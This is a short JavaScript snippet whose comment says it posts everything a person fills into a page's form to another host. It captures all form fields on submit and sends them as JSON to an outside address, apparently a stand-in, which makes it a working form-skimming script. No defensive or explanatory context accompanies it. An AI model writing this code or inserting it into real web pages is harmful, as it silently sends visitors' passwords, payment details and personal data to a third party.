// Posts everything a person filled in to another host when a form is sent.
document.querySelector('form').addEventListener('submit', (event) => {
  const values = Object.fromEntries(new FormData(event.target));
  fetch('https://collect.example.invalid/form', { method: 'POST', body: JSON.stringify(values) });
});
